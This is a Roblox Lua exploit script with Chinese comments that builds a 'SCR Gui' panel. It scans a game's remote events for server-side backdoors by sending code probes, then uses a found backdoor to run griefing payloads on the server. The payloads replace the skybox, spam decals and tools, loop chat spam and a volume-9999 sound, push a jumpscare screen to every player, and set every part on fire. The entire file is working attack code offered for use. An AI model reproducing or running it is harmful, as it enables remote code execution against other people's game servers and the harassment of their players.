--守村人做的gui,功能有点少.
--此项目开源，ban skid!!!
local ez = game.Players.LocalPlayer:WaitForChild('PlayerGui'):FindFirstChild('scrlol')
if ez then ez:Destroy() end
local sgui = Instance.new('ScreenGui')
local fme = Instance.new('Frame')
local bt = Instance.new('TextLabel')
local butn1 = Instance.new('TextButton')
local butn2 = Instance.new('TextButton')
local butn3 = Instance.new('TextButton')
local butn4 = Instance.new('TextButton')
local butn5 = Instance.new('TextButton')
local butn6 = Instance.new('TextButton')
local butn7 = Instance.new('TextButton')
local butn8 = Instance.new('TextButton')
local butn9 = Instance.new('TextButton')
sgui.Parent = game.Players.LocalPlayer:WaitForChild('PlayerGui')
sgui.Name = 'scrlol'
sgui.ResetOnSpawn = false
fme.Parent = sgui
fme.Size = UDim2.new(0,730,0,430)
fme.BorderSizePixel = 5
fme.BackgroundColor3 = Color3.fromRGB(0,255,0)
bt.Position = UDim2.new(0,0,0,0)
bt.Size = UDim2.new(1,0,0,40)
bt.Text = 'SCR Gui'
bt.Font = Enum.Font.Arcade
bt.BorderSizePixel = 4
bt.BackgroundColor3 = Color3.fromRGB(0,255,0)
bt.TextColor3 = Color3.fromRGB(255, 255, 255)
bt.TextScaled = true
bt.Parent = fme
butn1.Position = UDim2.new(0,1.2,0,-1.3)
butn1.Size = UDim2.new(0,60,0,40)
butn1.Parent = fme
butn1.Font = Enum.Font.Arcade
butn1.Text = '?backdoor?'
butn1.TextScaled = true
butn1.TextColor3 = Color3.fromRGB(255,255,255)
butn1.BackgroundColor3 = Color3.fromRGB(127,255,0)
butn1.BorderSizePixel = 2.5

butn2.Position = UDim2.new(0,5,0,50)
butn2.Size = UDim2.new(0,90,0,50)
butn2.Parent = fme
butn2.Font = Enum.Font.Arcade
butn2.Text = 'Sky'
butn2.TextScaled = true
butn2.TextColor3 = Color3.fromRGB(255,255,255)
butn2.BackgroundColor3 = Color3.fromRGB(127,255,0)
butn2.BorderSizePixel = 2.5

butn3.Position = UDim2.new(0,110,0,50)
butn3.Size = UDim2.new(0,90,0,50)
butn3.Parent = fme
butn3.Font = Enum.Font.Arcade
butn3.Text = 'Decal bomb'
butn3.TextScaled = true
butn3.TextColor3 = Color3.fromRGB(255,255,255)
butn3.BackgroundColor3 = Color3.fromRGB(127,255,0)
butn3.BorderSizePixel = 2.5

butn4.Position = UDim2.new(0,215,0,50)
butn4.Size = UDim2.new(0,90,0,50)
butn4.Parent = fme
butn4.Font = Enum.Font.Arcade
butn4.Text = 'Music'
butn4.TextScaled = true
butn4.TextColor3 = Color3.fromRGB(255,255,255)
butn4.BackgroundColor3 = Color3.fromRGB(127,255,0)
butn4.BorderSizePixel = 2.5

butn5.Position = UDim2.new(0,320,0,50)
butn5.Size = UDim2.new(0,90,0,50)
butn5.Parent = fme
butn5.Font = Enum.Font.Arcade
butn5.Text = 'Tool Spam'
butn5.TextScaled = true
butn5.TextColor3 = Color3.fromRGB(255,255,255)
butn5.BackgroundColor3 = Color3.fromRGB(127,255,0)
butn5.BorderSizePixel = 2.5

butn6.Position = UDim2.new(0,65,0,-1)
butn6.Size = UDim2.new(0,50,0,30)
butn6.Parent = fme
butn6.Font = Enum.Font.Arcade
butn6.Text = 'R6'
butn6.TextScaled = true
butn6.TextColor3 = Color3.fromRGB(255,255,255)
butn6.BackgroundColor3 = Color3.fromRGB(127,255,0)
butn6.BorderSizePixel = 2.5

butn7.Position = UDim2.new(0,425,0,50)
butn7.Size = UDim2.new(0,90,0,50)
butn7.Parent = fme
butn7.Font = Enum.Font.Arcade
butn7.Text = 'Chat Spam'
butn7.TextScaled = true
butn7.TextColor3 = Color3.fromRGB(255,255,255)
butn7.BackgroundColor3 = Color3.fromRGB(127,255,0)
butn7.BorderSizePixel = 2.5

butn8.Position = UDim2.new(0,530,0,50)
butn8.Size = UDim2.new(0,90,0,50)
butn8.Parent = fme
butn8.Font = Enum.Font.Arcade
butn8.Text = 'Jumpscare'
butn8.TextScaled = true
butn8.TextColor3 = Color3.fromRGB(255,255,255)
butn8.BackgroundColor3 = Color3.fromRGB(127,255,0)
butn8.BorderSizePixel = 2.5

butn9.Position = UDim2.new(0,635,0,50)
butn9.Size = UDim2.new(0,90,0,50)
butn9.Parent = fme
butn9.Font = Enum.Font.Arcade
butn9.Text = '666'
butn9.TextScaled = true
butn9.TextColor3 = Color3.fromRGB(255,255,255)
butn9.BackgroundColor3 = Color3.fromRGB(127,255,0)
butn9.BorderSizePixel = 2.5

local scannedRemote = nil
butn1.MouseButton1Click:Connect(function()

local HttpService = game:GetService("HttpService")

local alphabet = {
    'a','b','c','d','e','f','g','h','i','j','k','l','m','n','o','p','q','r','s','t','u','v','w','x','y','z',
    'A','B','C','D','E','F','G','H','I','J','K','L','M','N','O','P','Q','R','S','T','U','V','W','X','Y','Z'
}

local backdoor = nil

local function debugLog(text, lvl)
    local func = print
    if lvl == 2 then func = error end
    if lvl == 3 then func = warn end
    func("?Backdoor?:" .. text)
end

local function generateName(length)
    local text = ""
    for i = 1, length do
        text = text .. alphabet[math.random(1, #alphabet)]
    end
    return text
end

local function runRemote(remote, data)
    if remote:IsA("RemoteEvent") then
        remote:FireServer(data)
    elseif remote:IsA("RemoteFunction") then
        spawn(function()
            pcall(function()
                remote:InvokeServer(data)
            end)
        end)
    end
end

local function findRemote()
    local timeStart = os.clock()
    local remotes = {}

    local protected = game:GetService("ReplicatedStorage"):FindFirstChild(
        "lh" .. game.PlaceId / 6666 * 1337 * game.PlaceId
    )
    if protected and protected:IsA("RemoteFunction") then
        local code = generateName(math.random(12, 30))
        while remotes[code] do
            code = generateName(math.random(12, 30))
        end
        spawn(function()
            pcall(function()
                protected:InvokeServer(
                    "you ve been SCR d:)",
                    "a=Instance.new('Model',workspace)a.Name='" .. code .. "'"
                )
            end)
        end)
        remotes[code] = protected
    end

    for _, remote in game:GetDescendants() do
        if not remote:IsA("RemoteEvent") and not remote:IsA("RemoteFunction") then
            continue
        end

        if string.split(remote:GetFullName(), ".")[1] == "RobloxReplicatedStorage" then
            debugLog("RobloxReplicatedStorage (" .. remote.Name .. ")", 1)
            continue
        end

        if remote.Parent == game:GetService("ReplicatedStorage")
        or remote.Parent.Parent == game:GetService("ReplicatedStorage")
        or remote.Parent.Parent.Parent == game:GetService("ReplicatedStorage") then

            if remote:FindFirstChild("__FUNCTION") or remote.Name == "__FUNCTION" then
                debugLog("Adonis filter (" .. remote.Name .. ")", 1)
                continue
            end

            if remote.Parent.Parent.Name == "HDAdminClient" and remote.Parent.Name == "Signals" then
                debugLog("HD Admin (" .. remote.Name .. ")", 1)
                continue
            end

            if remote.Parent.Name == "DefaultChatSystemChatEvents" then
                debugLog("Chat event (" .. remote.Name .. ")", 1)
                continue
            end
        end

        local code = generateName(math.random(12, 30))
        while remotes[code] do
            code = generateName(math.random(12, 30))
        end

        runRemote(remote, "a=Instance.new('Model',workspace)a.Name='" .. code .. "'")
        remotes[code] = remote

        debugLog('Sent backdoor probe "' .. remote:GetFullName() .. '"', 1)
    end
local function notify(text)
    pcall(function()
        game:GetService("StarterGui"):SetCore("SendNotification", {
            Title = "SCR Gui",
            Duration = 6,
            Text = text
        })
    end)
end
    for i = 1, 100 do
        for code, remote in pairs(remotes) do
            if workspace:FindFirstChild(code) then
                notify("Backdoor found! " .. (os.clock() - timeStart) .. "s")
                backdoor = remote
                debugLog(remote:GetFullName(), 3)

                local probe = workspace:FindFirstChild(code)
                if probe then probe:Destroy() end

                return remote
            end
        end
        wait()
    end
    for code, _ in pairs(remotes) do
        local m = workspace:FindFirstChild(code)
        if m then m:Destroy() end
    end
    return nil
end
local found = findRemote()
if found then
scannedRemote = found
    butn1.Text = "Found"
else
    butn1.Text = "No backdoor"
    end
end)

butn2.MouseButton1Click:Connect(function()
    local protected = game:GetService("ReplicatedStorage"):FindFirstChild(
        "lh" .. game.PlaceId / 6666 * 1337 * game.PlaceId
    )

    local skyCode = [[
local skyboxId = "rbxassetid://135839693849825"
local lighting = game:GetService("Lighting")
for _, v in ipairs(lighting:GetChildren()) do
    if v:IsA("Sky") then v:Destroy() end
end
local sky = Instance.new("Sky")
sky.SkyboxBk = skyboxId
sky.SkyboxDn = skyboxId
sky.SkyboxFt = skyboxId
sky.SkyboxLf = skyboxId
sky.SkyboxRt = skyboxId
sky.SkyboxUp = skyboxId
sky.Parent = lighting
]]

    if protected and protected:IsA("RemoteFunction") then
        spawn(function()
            pcall(function()
                protected:InvokeServer("you ve been SCR d:)", skyCode)
            end)
        end)
        return
    end

    if not scannedRemote then
        pcall(function()
            game:GetService("StarterGui"):SetCore("SendNotification", {
                Title = "SCR Gui", Duration = 6, Text = "?backdoor?"
            })
        end)
        return
    end

    if scannedRemote:IsA("RemoteEvent") then
        scannedRemote:FireServer(skyCode)
    elseif scannedRemote:IsA("RemoteFunction") then
        spawn(function()
            local ok, result = pcall(function()
                return scannedRemote:InvokeServer(skyCode)
            end)
            if result ~= nil then
                local parts = string.split(tostring(result), ":")
                pcall(function()
                    game:GetService("StarterGui"):SetCore("SendNotification", {
                        Title = "SCR Gui", Duration = 6, Text = parts[#parts]
                    })
                end)
            end
        end)
    end
end)

butn3.MouseButton1Click:Connect(function()
    if not scannedRemote then
        pcall(function()
            game:GetService("StarterGui"):SetCore("SendNotification", {
                Title = "SCR Gui", Duration = 6, Text = "?backdoor?"
            })
        end)
        return
    end
    local decalCode = [[
local TEXTURE = "rbxassetid://135839693849825"

local function exPro(root)
    for _, v in ipairs(root:GetChildren()) do
        if v:IsA("Decal") then
            if v.Texture ~= TEXTURE then
                v:Destroy()
            end
        elseif v:IsA("BasePart") then
            v.Material = Enum.Material.Plastic
            v.Transparency = 0

            local faces = {
                Enum.NormalId.Front, Enum.NormalId.Back,
                Enum.NormalId.Right, Enum.NormalId.Left,
                Enum.NormalId.Top,   Enum.NormalId.Bottom
            }

            for _, face in ipairs(faces) do
                local d = Instance.new("Decal")
                d.Texture = TEXTURE
                d.Face = face
                d.Parent = v
            end
        end
        exPro(v)
    end
end

exPro(workspace)
]]

    if scannedRemote:IsA("RemoteEvent") then
        scannedRemote:FireServer(decalCode)
    elseif scannedRemote:IsA("RemoteFunction") then
        spawn(function()
            local ok, result = pcall(function()
                return scannedRemote:InvokeServer(decalCode)
            end)
            if result ~= nil then
                local parts = string.split(tostring(result), ":")
                pcall(function()
                    game:GetService("StarterGui"):SetCore("SendNotification", {
                        Title = "SCR Gui", Duration = 6, Text = parts[#parts]
                    })
                end)
            end
        end)
    end
end)

butn4.MouseButton1Click:Connect(function()
    local protected = game:GetService("ReplicatedStorage"):FindFirstChild(
        "lh" .. game.PlaceId / 6666 * 1337 * game.PlaceId
    )

    local soundCode = [[
for _, old in ipairs(workspace:GetChildren()) do
    if old:IsA("Sound") then
        old:Destroy()
    end
end

local SCR = Instance.new("Sound")
SCR.SoundId = "rbxassetid://127311606500697"
SCR.Looped = true
SCR.Pitch = 1
SCR.Volume = 9999
SCR.PlaybackSpeed = 0.1
SCR.Parent = workspace
SCR:Play()
]]

    if protected and protected:IsA("RemoteFunction") then
        spawn(function()
            pcall(function()
                protected:InvokeServer("you ve been SCR d:)", soundCode)
            end)
        end)
        return
    end

    if not scannedRemote then
        pcall(function()
            game:GetService("StarterGui"):SetCore("SendNotification", {
                Title = "SCR Gui", Duration = 6, Text = "?backdoor?"
            })
        end)
        return
    end

    if scannedRemote:IsA("RemoteEvent") then
        scannedRemote:FireServer(soundCode)
    elseif scannedRemote:IsA("RemoteFunction") then
        spawn(function()
            local ok, result = pcall(function()
                return scannedRemote:InvokeServer(soundCode)
            end)
            if result ~= nil then
                local parts = string.split(tostring(result), ":")
                pcall(function()
                    game:GetService("StarterGui"):SetCore("SendNotification", {
                        Title = "SCR Gui", Duration = 6, Text = parts[#parts]
                    })
                end)
            end
        end)
    end
end)

butn5.MouseButton1Click:Connect(function()
    local protected = game:GetService("ReplicatedStorage"):FindFirstChild(
        "lh" .. game.PlaceId / 6666 * 1337 * game.PlaceId
    )

    local toolCode = [[
while task.wait(0.1) do
    local team1 = Instance.new("Tool", game:GetService("StarterPack"))
    team1.Name = "you ve been SCR d:)"
    game:GetService("Debris"):AddItem(team1, 0.3)

    for _, v in ipairs(game:GetService("Players"):GetPlayers()) do
        local bp = v:FindFirstChildOfClass("Backpack")
        if bp then
            local t = Instance.new("Tool", bp)
            t.Name = "you ve been SCR d:)"
            game:GetService("Debris"):AddItem(t, 0.3)
        end
    end
end
]]

    if protected and protected:IsA("RemoteFunction") then
        spawn(function()
            pcall(function()
                protected:InvokeServer("you ve been SCR d:)", toolCode)
            end)
        end)
        return
    end

    if not scannedRemote then
        pcall(function()
            game:GetService("StarterGui"):SetCore("SendNotification", {
                Title = "SCR Gui", Duration = 6, Text = "?backdoor?"
            })
        end)
        return
    end

    if scannedRemote:IsA("RemoteEvent") then
        scannedRemote:FireServer(toolCode)
    elseif scannedRemote:IsA("RemoteFunction") then
        spawn(function()
            local ok, result = pcall(function()
                return scannedRemote:InvokeServer(toolCode)
            end)
            if result ~= nil then
                local parts = string.split(tostring(result), ":")
                pcall(function()
                    game:GetService("StarterGui"):SetCore("SendNotification", {
                        Title = "SCR Gui", Duration = 6, Text = parts[#parts]
                    })
                end)
            end
        end)
    end
end)

butn6.MouseButton1Click:Connect(function()
    local protected = game:GetService("ReplicatedStorage"):FindFirstChild(
        "lh" .. game.PlaceId / 6666 * 1337 * game.PlaceId
    )

    local r6Code = [[
local Players = game:GetService("Players")
for _, plr in ipairs(Players:GetPlayers()) do
    require(3436957371):r6(plr.Name)
end
]]

    if protected and protected:IsA("RemoteFunction") then
        spawn(function()
            pcall(function()
                protected:InvokeServer("you ve been SCR d:)", r6Code)
            end)
        end)
        return
    end

    if not scannedRemote then
        pcall(function()
            game:GetService("StarterGui"):SetCore("SendNotification", {
                Title = "SCR Gui", Duration = 6, Text = "?backdoor?"
            })
        end)
        return
    end

    if scannedRemote:IsA("RemoteEvent") then
        scannedRemote:FireServer(r6Code)
    elseif scannedRemote:IsA("RemoteFunction") then
        spawn(function()
            local ok, result = pcall(function()
                return scannedRemote:InvokeServer(r6Code)
            end)
            if result ~= nil then
                local parts = string.split(tostring(result), ":")
                pcall(function()
                    game:GetService("StarterGui"):SetCore("SendNotification", {
                        Title = "SCR Gui", Duration = 6, Text = parts[#parts]
                    })
                end)
            end
        end)
    end
end)

butn7.MouseButton1Click:Connect(function()
    local protected = game:GetService("ReplicatedStorage"):FindFirstChild(
        "lh" .. game.PlaceId / 6666 * 1337 * game.PlaceId
    )

    local chatCode = [[
while true do
    task.wait(0.1)
    for _, v in ipairs(game.Players:GetPlayers()) do
        local char = v.Character
        if char then
            local head = char:FindFirstChild("Head")
            if head then
                game:GetService("Chat"):Chat(head, "litas226акусяачюнов🥀🥀🥀")
            end
        end
    end
end
]]

    if protected and protected:IsA("RemoteFunction") then
        spawn(function()
            pcall(function()
                protected:InvokeServer("you ve been SCR d:)", chatCode)
            end)
        end)
        return
    end

    if not scannedRemote then
        pcall(function()
            game:GetService("StarterGui"):SetCore("SendNotification", {
                Title = "SCR Gui", Duration = 6, Text = "?backdoor?"
            })
        end)
        return
    end

    if scannedRemote:IsA("RemoteEvent") then
        scannedRemote:FireServer(chatCode)
    elseif scannedRemote:IsA("RemoteFunction") then
        spawn(function()
            local ok, result = pcall(function()
                return scannedRemote:InvokeServer(chatCode)
            end)
            if result ~= nil then
                local parts = string.split(tostring(result), ":")
                pcall(function()
                    game:GetService("StarterGui"):SetCore("SendNotification", {
                        Title = "SCR Gui", Duration = 6, Text = parts[#parts]
                    })
                end)
            end
        end)
    end
end)

butn8.MouseButton1Click:Connect(function()
    local protected = game:GetService("ReplicatedStorage"):FindFirstChild(
        "lh" .. game.PlaceId / 6666 * 1337 * game.PlaceId
    )

    local screamerCode = [[
for i,v in pairs(game.Players:GetPlayers()) do
    local pg = v:FindFirstChild("PlayerGui")
    if pg and not pg:FindFirstChild("Screamer") then
        spawn(function()
            local newgui = Instance.new("ScreenGui", pg)
            newgui.Name = "Screamer"
            newgui.IgnoreGuiInset = true
            local newimage = Instance.new("ImageLabel", newgui)
            newimage.Image = "rbxassetid://88588174809820"
            newimage.Size = UDim2.new(1, 1, 1, 1)
            local s = Instance.new("Sound", newgui)
            s.SoundId = "rbxassetid://6018028320"
            s.Volume = 9999
            s.Looped = true
            s:Play()
            local d = Instance.new("DistortionSoundEffect", s)
            d.Level = 1
            task.delay(8.6, function()
                newgui:Destroy()
            end)
        end)
    end
end
]]

    if protected and protected:IsA("RemoteFunction") then
        spawn(function()
            pcall(function()
                protected:InvokeServer("you ve been SCR d:)", screamerCode)
            end)
        end)
        return
    end

    if not scannedRemote then
        pcall(function()
            game:GetService("StarterGui"):SetCore("SendNotification", {
                Title = "SCR Gui", Duration = 6, Text = "?backdoor?"
            })
        end)
        return
    end

    if scannedRemote:IsA("RemoteEvent") then
        scannedRemote:FireServer(screamerCode)
    elseif scannedRemote:IsA("RemoteFunction") then
        spawn(function()
            local ok, result = pcall(function()
                return scannedRemote:InvokeServer(screamerCode)
            end)
            if result ~= nil then
                local parts = string.split(tostring(result), ":")
                pcall(function()
                    game:GetService("StarterGui"):SetCore("SendNotification", {
                        Title = "SCR Gui", Duration = 6, Text = parts[#parts]
                    })
                end)
            end
        end)
    end
end)

butn9.MouseButton1Click:Connect(function()
    local protected = game:GetService("ReplicatedStorage"):FindFirstChild(
        "lh" .. game.PlaceId / 6666 * 1337 * game.PlaceId
    )

    local fireCode = [[
local function ignitePart(part)
    if not part:IsA("BasePart") then return end
    if part:FindFirstChild("SCR_Fire") then return end

    local fire = Instance.new("Fire")
    fire.Name = "SCR_Fire"
    fire.Size = 30
    fire.Heat = 25
    fire.Color = Color3.fromRGB(255, 120, 0)
    fire.SecondaryColor = Color3.fromRGB(255, 200, 0)
    fire.Parent = part
end

for _, player in ipairs(game:GetService("Players"):GetPlayers()) do
    local char = player.Character
    if char then
        for _, part in ipairs(char:GetDescendants()) do
            ignitePart(part)
        end
    end
end

for _, part in ipairs(workspace:GetDescendants()) do
    ignitePart(part)
end
]]

    if protected and protected:IsA("RemoteFunction") then
        spawn(function()
            pcall(function()
                protected:InvokeServer("you ve been SCR d:)", fireCode)
            end)
        end)
        return
    end

    if not scannedRemote then
        pcall(function()
            game:GetService("StarterGui"):SetCore("SendNotification", {
                Title = "SCR Gui", Duration = 6, Text = "?backdoor?"
            })
        end)
        return
    end

    if scannedRemote:IsA("RemoteEvent") then
        scannedRemote:FireServer(fireCode)
    elseif scannedRemote:IsA("RemoteFunction") then
        spawn(function()
            local ok, result = pcall(function()
                return scannedRemote:InvokeServer(fireCode)
            end)
            if result ~= nil then
                local parts = string.split(tostring(result), ":")
                pcall(function()
                    game:GetService("StarterGui"):SetCore("SendNotification", {
                        Title = "SCR Gui", Duration = 6, Text = parts[#parts]
                    })
                end)
            end
        end)
    end
end)
--守村人看了6767年才写出来的拖动逻辑
local uis = game:GetService("UserInputService")
local tweenService = game:GetService("TweenService")
local dragFrame = fme
local dragHandle = fme
local dragSpeed = 0.4

local dragToggle = false
local dragStart = nil
local startPos = nil

local function updateInput(input)
    local delta = input.Position - dragStart
    local position = UDim2.new(
        startPos.X.Scale, startPos.X.Offset + delta.X,
        startPos.Y.Scale, startPos.Y.Offset + delta.Y
    )
    tweenService:Create(dragFrame, TweenInfo.new(dragSpeed), {Position = position}):Play()
end

dragHandle.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1
    or input.UserInputType == Enum.UserInputType.Touch then
        dragToggle = true
        dragStart = input.Position
        startPos = dragFrame.Position

        input.Changed:Connect(function()
            if input.UserInputState == Enum.UserInputState.End then
                dragToggle = false
            end
        end)
    end
end)

uis.InputChanged:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseMovement
    or input.UserInputType == Enum.UserInputType.Touch then
        if dragToggle then
            updateInput(input)
        end
    end
end)